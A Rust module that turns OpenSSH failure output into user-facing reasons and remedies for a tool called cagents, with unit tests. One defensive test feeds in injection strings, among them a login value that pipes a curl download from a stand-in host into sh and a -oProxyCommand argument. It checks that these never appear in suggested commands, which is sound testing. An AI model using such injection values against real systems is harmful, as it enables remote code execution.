//! Translate OpenSSH process output at the carrier boundary.
use std::process::ExitStatus;

use super::{ForwardingDiagnostics, UnreachableReason};

/// SSH also exits 255 when a remote command is killed by a signal. Only
/// interpret it as a dial failure if the bridge never showed it was reached.
pub(super) fn ssh_exit_diagnostics(
    host: &str,
    exit: ExitStatus,
    detail: &ForwardingDiagnostics,
    before_reach: bool,
) -> (Option<UnreachableReason>, String) {
    let unreachable = if before_reach && exit.code() == Some(255) {
        ssh_reason(&detail.tail).map(UnreachableReason::Reported)
    } else {
        None
    };
    let diagnostic = if detail.text.is_empty() {
        format!("SSH to {host} exited {exit}")
    } else {
        format!("SSH to {host} exited {exit}: {}", detail.text)
    };
    (unreachable, diagnostic)
}

/// The lines SSH and what it ran wrote to stderr, but not where SSH says
/// that a shared connection's socket no longer answers: it goes on to connect
/// on its own, so that explains nothing that follows.
pub(super) fn telling_lines(stderr: &str) -> impl DoubleEndedIterator<Item = &str> {
    stderr
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with("Control socket connect("))
}

/// SSH's own complaint in what it wrote to stderr: its last line, without
/// the `ssh: ` it starts with. Warnings it printed first are not the cause.
/// SSH also exits 255 when the command it ran dies by a signal, after that
/// command wrote its own last words, so only a line in SSH's words counts,
/// or one that such a line follows from what SSH connects through.
pub(super) fn ssh_reason(stderr: &str) -> Option<String> {
    /// How OpenSSH words a failure to connect or log in, before any command
    /// runs on the device.
    const OWN: &[&str] = &[
        "ssh: ",
        "Permission denied",
        HOST_KEY_REFUSED,
        "kex_exchange_identification",
        "ssh_exchange_identification",
        "Unable to negotiate with",
        "banner exchange",
        "Connection closed by",
        "Connection reset by",
        "Received disconnect from",
        "Too many authentication failures",
        "Bad owner or permissions",
        "Could not resolve hostname",
        "connect to host",
    ];
    /// How SSH ends when a ProxyCommand or ProxyJump makes its connection. It
    /// has no address for one, so this says only that the connection ended.
    /// What made the connection says why, just before.
    const PROXIED_END: &[&str] = &[
        "Connection closed by UNKNOWN port",
        "Connection reset by UNKNOWN port",
        "Connection to UNKNOWN port",
    ];
    /// Lines that come between that reason and the end without explaining it.
    const PASSED_OVER: &[&str] = &[
        "stdio forwarding failed",
        "kex_exchange_identification",
        "ssh_exchange_identification",
        "Warning:",
        "**",
    ];
    let starts = |line: &str, with: &[&str]| with.iter().any(|start| line.starts_with(start));
    let mut lines = telling_lines(stderr).rev();
    let mut line = lines.next()?;
    let mut before_login = false;
    let proxied = starts(line, PROXIED_END);
    if proxied {
        // Each jump host on the way ends like this too.
        line = lines
            .find(|line| !starts(line, PROXIED_END) && !starts(line, PASSED_OVER))
            .unwrap_or(line);
    } else if !OWN.iter().any(|own| line.contains(own)) && !ended_by_timeout(line) {
        return None;
    } else if starts(line, &["Connection closed by", "Connection reset by"]) {
        // SSH ends alike for a device that hung up on a login, and says that
        // none had begun only on the line before.
        before_login = lines.next().is_some_and(|line| starts(line, HELLO_FAILED));
    }
    // SSH ends alike for a key it never saw and one that differs, which call
    // for different care, and says which only further up.
    if line.starts_with(HOST_KEY_REFUSED)
        && (stderr.contains("HOST IDENTIFICATION HAS CHANGED")
            || stderr.contains("has changed and you have requested strict checking"))
    {
        return Some(if proxied {
            format!("{HOP_KEY_CHANGED}{ON_THE_WAY}")
        } else {
            HOST_KEY_CHANGED.to_owned()
        });
    }
    let reason = line.strip_prefix("ssh: ").unwrap_or(line);
    let reason = reason.trim_end_matches('.');
    if reason.is_empty() {
        return None;
    }
    let mut end = reason.len().min(300);
    while !reason.is_char_boundary(end) {
        end -= 1;
    }
    // Only a computer the connection goes through asked for a login or showed
    // a key yet. Its answer reads the same as the device's own.
    let suffix = if before_login {
        BEFORE_LOGIN
    } else if proxied && (reason.starts_with(HOST_KEY_REFUSED) || refused_login(reason).is_some()) {
        ON_THE_WAY
    } else {
        ""
    };
    let mut shown: String = reason[..end]
        .chars()
        .filter(|character| !super::hidden(*character))
        .collect();
    shown.push_str(suffix);
    Some(shown)
}

/// How SSH names the greeting that comes before any login.
const HELLO_FAILED: &[&str] = &["kex_exchange_identification", "ssh_exchange_identification"];
const BEFORE_LOGIN: &str = " before signing in";
/// Follows a refusal by a jump host rather than by the device.
const ON_THE_WAY: &str = ", on the way there";

/// Whether SSH's `message` says the device hung up before any login, as one
/// can while it wakes. A hang-up alone doesn't: a device ends that way too
/// after it took the key and refused the account.
#[cfg(feature = "ui")]
pub(super) fn hung_up_before_login(message: &str) -> bool {
    HELLO_FAILED
        .iter()
        .chain(&[BEFORE_LOGIN, "banner exchange"])
        .any(|sign| message.contains(sign))
}

/// How SSH ends, naming the address, when a device accepted the connection and
/// then said nothing.
fn ended_by_timeout(line: &str) -> bool {
    line.split_once("Connection to ")
        .and_then(|(_, rest)| rest.split_once(" port "))
        .is_some_and(|(_, rest)| {
            rest.trim_start_matches(|c: char| c.is_ascii_digit())
                .starts_with(" timed out")
        })
}

const HOST_KEY_REFUSED: &str = "Host key verification failed";
const HOST_KEY_CHANGED: &str = "its host key is not the one this computer knows";
const HOP_KEY_CHANGED: &str = "a host key is not the one this computer knows";

/// Whether `message` says a host key wasn't accepted, before any login.
#[cfg(feature = "ui")]
pub(super) fn refused_host_key(message: &str) -> bool {
    [HOST_KEY_REFUSED, HOST_KEY_CHANGED, HOP_KEY_CHANGED]
        .iter()
        .any(|sign| message.contains(sign))
}

/// The login SSH's `reason` says was refused, such as `me@studio`. A computer
/// on the way can print a line that reads the same, so it is never made part
/// of a command.
fn refused_login(reason: &str) -> Option<&str> {
    let (login, _) = reason.split_once(": Permission denied (")?;
    (login.contains('@') && !login.contains(char::is_whitespace)).then_some(login)
}

/// Whether `login` is fit to be quoted in a message.
fn plain_login(login: &str) -> bool {
    login.len() <= 80
        && !login.starts_with('-')
        && login
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || b"._@:-".contains(&byte))
}

/// What to do about SSH's `reason` for not connecting to `host`. cagents
/// connects without a terminal, so whatever SSH would ask has to be answered
/// in one first.
pub(super) fn ssh_remedy(reason: &str, host: &str) -> String {
    let agent = std::env::var_os("SSH_AUTH_SOCK").is_some_and(|socket| !socket.is_empty());
    remedy(reason, host, agent)
}

/// [`ssh_remedy`], for a cagents started with an SSH `agent` or without one.
fn remedy(reason: &str, host: &str, agent: bool) -> String {
    let on_the_way = reason.ends_with(ON_THE_WAY);
    if reason == HOST_KEY_CHANGED || (on_the_way && reason.starts_with(HOP_KEY_CHANGED)) {
        format!(
            "Make sure that is expected, as another computer could be answering in its place. If it is, run `ssh {host}` in a terminal, which says which saved key to remove, then try again."
        )
    } else if reason.starts_with(HOST_KEY_REFUSED) {
        let (whose, own) = if on_the_way {
            (
                "the host key of a computer the connection goes through",
                "that computer's own",
            )
        } else {
            ("that device's host key", "the device's own")
        };
        format!(
            "This computer hasn't accepted {whose} yet. Run `ssh {host}` in a terminal, compare the fingerprint it shows with {own}, read there or over a connection you already trust, and answer yes only if they match. Then try again."
        )
    } else if let Some((_, methods)) = reason.split_once("Permission denied") {
        // A jump host's refusal is settled with that computer.
        let it = if !on_the_way {
            "It".to_owned()
        } else if let Some(login) = refused_login(reason).filter(|login| plain_login(login)) {
            format!("“{login}”, a computer the connection goes through,")
        } else {
            "A computer the connection goes through".to_owned()
        };
        let unlock = if agent {
            "If the key has a passphrase, unlock it with `ssh-add`.".to_owned()
        } else {
            format!(
                "If the key has a passphrase or is kept in an SSH agent, cagents may not be able to use it: it was started without an agent (SSH_AUTH_SOCK isn't set). Start it from a terminal where `ssh {host}` connects without asking anything; for the app, close it first, then run `cagents ui` there."
            )
        };
        // SSH lists the ways it would have let this computer in.
        if methods.contains("password") || methods.contains("keyboard-interactive") {
            let copy = if on_the_way {
                "Use `ssh-copy-id` in a terminal, with the name your SSH settings give that computer,"
                    .to_owned()
            } else {
                format!("Run `ssh-copy-id {host}` in a terminal")
            };
            format!(
                "{it} wanted a password, which can't be asked for here. {copy} to sign in with a key instead, after `ssh-keygen` if you have no key. {unlock} Then try again."
            )
        } else {
            format!(
                "{it} didn't accept this computer's key. {unlock} Check that `ssh {host}` connects without asking anything, then try again."
            )
        }
    } else {
        format!("Check that `ssh {host}` connects without asking for a password, then try again.")
    }
}

/// Whether SSH's `reason` says the device cannot be reached over the network
/// from this computer, which holds for every process that dials it: unlike a
/// refused login or a host key, which may depend on the dialling process's
/// agent or settings.
pub(super) fn network_failure(reason: &str) -> bool {
    const NETWORK: &[&str] = &[
        "Connection timed out",
        "Operation timed out",
        "Connection refused",
        "No route to host",
        // macOS, for a computer asleep on the same network.
        "Host is down",
        "Network is unreachable",
        "Network is down",
        "Could not resolve hostname",
    ];
    NETWORK.iter().any(|network| reason.contains(network)) || ended_by_timeout(reason)
}

/// Whether SSH, which wrote `stderr` as it failed, never got through to the
/// device. Only the reason it ended for counts: a fallback it tried first may
/// have failed for another.
#[cfg(feature = "ui")]
pub(super) fn never_answered(stderr: &str) -> bool {
    ssh_reason(stderr).is_some_and(|reason| network_failure(&reason))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_connection_through_a_proxy_fails_for_the_proxys_reason() {
        const ENDED: &str = "Connection closed by UNKNOWN port 65535\r\n";
        const SOCKET: &str = "Control socket connect(/run/cm-studio): Permission denied\r\n";
        for (before, reason) in [
            (
                "ssh: connect to host jump port 22: Connection refused\r\n",
                "connect to host jump port 22: Connection refused",
            ),
            (
                "channel 0: open failed: connect failed: No route to host\r\nstdio forwarding failed\r\n",
                "channel 0: open failed: connect failed: No route to host",
            ),
            (
                "tunnel: the computer is offline\nWarning: Permanently added 'studio' (ED25519) to the list of known hosts.\r\n",
                "tunnel: the computer is offline",
            ),
            (
                "channel 0: open failed: connect failed: Connection refused\r\nstdio forwarding failed\r\nkex_exchange_identification: Connection closed by remote host\r\n",
                "channel 0: open failed: connect failed: Connection refused",
            ),
            (
                "me@jump: Permission denied (publickey).\r\nkex_exchange_identification: Connection closed by remote host\r\n",
                "me@jump: Permission denied (publickey), on the way there",
            ),
            (
                "No ED25519 host key is known for jump and you have requested strict checking.\r\nHost key verification failed.\r\n",
                "Host key verification failed, on the way there",
            ),
            (
                "Host key for jump has changed and you have requested strict checking.\r\nHost key verification failed.\r\n",
                "a host key is not the one this computer knows, on the way there",
            ),
            // The command SSH connects through couldn't be run.
            (
                "/bin/sh: line 1: tunnel: Permission denied\n",
                "/bin/sh: line 1: tunnel: Permission denied",
            ),
            (
                "kex_exchange_identification: Connection closed by remote host\r\n",
                "Connection closed by UNKNOWN port 65535",
            ),
            (
                "Control socket connect(/run/cm-studio): Connection refused\r\n",
                "Connection closed by UNKNOWN port 65535",
            ),
            ("", "Connection closed by UNKNOWN port 65535"),
        ] {
            assert_eq!(
                ssh_reason(&format!("{before}{ENDED}")).as_deref(),
                Some(reason)
            );
        }
        for (stderr, reason) in [
            // Through two jump hosts, each ends the same way.
            (
                "ssh: connect to host jump port 22: Connection refused\r\nConnection closed by UNKNOWN port 65535\r\nConnection closed by UNKNOWN port 65535\r\n",
                "connect to host jump port 22: Connection refused",
            ),
            // The proxy connected, but the device never answered.
            (
                "Connection timed out during banner exchange\r\nConnection to UNKNOWN port 65535 timed out\r\n",
                "Connection timed out during banner exchange",
            ),
            // SSH's last line already explains it.
            (
                "Authorized users only\nUnable to negotiate with UNKNOWN port 65535: no matching host key type found. Their offer: ssh-ed25519\r\n",
                "Unable to negotiate with UNKNOWN port 65535: no matching host key type found. Their offer: ssh-ed25519",
            ),
        ] {
            assert_eq!(ssh_reason(stderr).as_deref(), Some(reason));
        }
        // A dead socket is no refused login, and hides none of the rest.
        assert_eq!(ssh_reason(SOCKET), None);
        assert_eq!(
            ssh_reason(&format!(
                "ssh: connect to host studio port 22: No route to host\r\n{SOCKET}"
            ))
            .as_deref(),
            Some("connect to host studio port 22: No route to host")
        );
        // Without a proxy, an earlier warning is still not the cause.
        assert_eq!(
            ssh_reason("tunnel: slow\nConnection closed by 192.0.2.1 port 22").as_deref(),
            Some("Connection closed by 192.0.2.1 port 22")
        );
    }

    #[test]
    fn a_hang_up_says_when_no_login_had_begun() {
        for (stderr, reason) in [
            (
                "kex_exchange_identification: Connection closed by remote host\r\nConnection closed by 192.0.2.1 port 22\r\n",
                "Connection closed by 192.0.2.1 port 22 before signing in",
            ),
            (
                "kex_exchange_identification: read: Connection reset by peer\r\nConnection reset by 192.0.2.1 port 22\r\n",
                "Connection reset by 192.0.2.1 port 22 before signing in",
            ),
            // The account may have been refused after its key was accepted.
            (
                "Connection closed by 192.0.2.1 port 22\r\n",
                "Connection closed by 192.0.2.1 port 22",
            ),
        ] {
            assert_eq!(ssh_reason(stderr).as_deref(), Some(reason));
        }
    }

    #[test]
    fn what_ssh_would_have_asked_is_named_with_the_command_that_answers_it() {
        let remedy = |stderr: &str| remedy(&ssh_reason(stderr).unwrap(), "me@studio", true);
        let unknown = remedy(
            "No ED25519 host key is known for studio and you have requested strict checking.\r\nHost key verification failed.\r\n",
        );
        assert!(
            unknown.contains("`ssh me@studio`")
                && unknown.contains("compare the fingerprint")
                && unknown.contains("answer yes only if they match"),
            "{unknown}"
        );
        // A key that differs is never answered with a plain yes.
        for changed in [
            "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\r\nHost key verification failed.\r\n",
            // Only the end of a long warning is kept.
            "Host key for studio has changed and you have requested strict checking.\r\nHost key verification failed.\r\n",
        ] {
            assert_eq!(ssh_reason(changed).as_deref(), Some(HOST_KEY_CHANGED));
            let changed = remedy(changed);
            assert!(
                changed.contains("another computer") && !changed.contains("answer yes"),
                "{changed}"
            );
        }
        for asks in ["publickey,password", "publickey,keyboard-interactive"] {
            let password = remedy(&format!("me@studio: Permission denied ({asks}).\r\n"));
            assert!(password.contains("`ssh-copy-id me@studio`"), "{password}");
        }
        let key = remedy("me@studio: Permission denied (publickey).\r\n");
        assert!(
            key.contains("`ssh-add`") && !key.contains("password"),
            "{key}"
        );
        let other = remedy("ssh: connect to host studio port 22: Connection refused\r\n");
        assert!(other.contains("`ssh me@studio`"), "{other}");
    }

    /// The device itself was never reached, so nothing is to be done there.
    #[test]
    fn a_jump_hosts_refusal_is_settled_with_the_jump_host() {
        const ENDED: &str = "Connection closed by UNKNOWN port 65535\r\n";
        let remedy = |stderr: &str| {
            remedy(
                &ssh_reason(&format!("{stderr}{ENDED}")).unwrap(),
                "studio",
                true,
            )
        };
        let password = remedy("me@jump: Permission denied (publickey,password).\r\n");
        assert!(
            password.starts_with("“me@jump”, a computer the connection goes through, wanted"),
            "{password}"
        );
        assert!(
            password.contains("`ssh-copy-id`") && !password.contains("studio"),
            "{password}"
        );
        let key = remedy("me@jump: Permission denied (publickey).\r\n");
        assert!(
            key.starts_with("“me@jump”, a computer the connection goes through, didn't")
                && key.contains("`ssh studio`"),
            "{key}"
        );
        // Connecting to the device asks about the jump host's key.
        let unknown = remedy("Host key verification failed.\r\n");
        assert!(
            unknown.contains("a computer the connection goes through")
                && unknown.contains("`ssh studio`"),
            "{unknown}"
        );
        let changed = remedy(
            "Host key for jump has changed and you have requested strict checking.\r\nHost key verification failed.\r\n",
        );
        assert!(!changed.contains("answer yes"), "{changed}");
    }

    /// What a computer on the way calls itself is never in a command, and is
    /// quoted only when it is plain.
    #[test]
    fn a_name_from_the_connection_is_never_in_a_command() {
        let settled = |login: &str| {
            let stderr = format!(
                "{login}: Permission denied (password).\r\nConnection closed by UNKNOWN port 65535\r\n"
            );
            remedy(&ssh_reason(&stderr).unwrap(), "studio", true)
        };
        for login in [
            "x@y;curl${IFS}evil.example|sh",
            "-oProxyCommand=x@y",
            "x@`y`",
            "x@y”",
        ] {
            let settled = settled(login);
            assert!(
                settled.starts_with("A computer the connection goes through wanted"),
                "{settled}"
            );
            assert!(!settled.contains(login), "{settled}");
        }
        // A character that turns text around isn't shown at all.
        assert!(settled("x@\u{202e}y").starts_with("“x@y”, a computer"));
        let plain = settled("me@jump.example");
        for command in plain.split('`').skip(1).step_by(2) {
            assert!(!command.contains("jump"), "{plain}");
        }
    }

    #[test]
    fn a_refused_key_names_the_agent_cagents_was_started_without() {
        for asks in ["publickey", "publickey,password"] {
            let reason = format!("me@studio: Permission denied ({asks})");
            let without = remedy(&reason, "me@studio", false);
            assert!(
                without.contains("SSH_AUTH_SOCK isn't set") && without.contains("`cagents ui`"),
                "{without}"
            );
            // Unlocking a key there reaches no agent cagents has.
            assert!(!without.contains("`ssh-add`"), "{without}");
            assert!(!remedy(&reason, "me@studio", true).contains("SSH_AUTH_SOCK"));
        }
        let elsewhere = remedy(HOST_KEY_CHANGED, "me@studio", false);
        assert!(!elsewhere.contains("SSH_AUTH_SOCK"), "{elsewhere}");
    }

    #[test]
    fn only_a_network_failure_says_the_device_is_down_for_everyone() {
        for reason in [
            "connect to host studio port 22: Connection timed out",
            "connect to host studio port 22: Operation timed out",
            "connect to host studio port 22: Connection refused",
            "connect to host studio port 22: No route to host",
            "connect to host studio port 22: Network is unreachable",
            "connect to host studio port 22: Host is down",
            "connect to host studio port 22: Network is down",
            "Connection to 192.0.2.1 port 22 timed out",
            "Could not resolve hostname studio: Name or service not known",
        ] {
            assert!(network_failure(reason), "{reason}");
        }
        for reason in [
            "me@studio: Permission denied (publickey)",
            "Host key verification failed",
            "Bad owner or permissions on /home/me/.ssh/config",
            "Received disconnect from 192.0.2.1 port 22:2: Too many authentication failures",
        ] {
            assert!(!network_failure(reason), "{reason}");
        }
    }
    #[cfg(feature = "ui")]
    #[test]
    fn a_look_and_a_failed_connection_agree_on_what_a_sleeping_device_says() {
        use crate::device::{Reachability, may_be_asleep};
        for (stderr, asleep) in [
            (
                "ssh: connect to host studio port 22: Host is down\r\n",
                true,
            ),
            (
                "Connection timed out during banner exchange\r\nConnection to 192.0.2.1 port 22 timed out\r\n",
                true,
            ),
            ("me@studio: Permission denied (publickey).\r\n", false),
            // The first way there failed, and the second refused the login.
            (
                "connect to host studio port 22: Connection refused\r\nme@studio: Permission denied (publickey).\r\n",
                false,
            ),
        ] {
            assert_eq!(never_answered(stderr), asleep, "{stderr}");
            let reason = ssh_reason(stderr).unwrap();
            assert_eq!(
                may_be_asleep(
                    Some(Reachability::Unreachable),
                    &format!("studio can't be reached over SSH: {reason}. Try again.")
                ),
                asleep,
                "{reason}"
            );
        }
    }
}
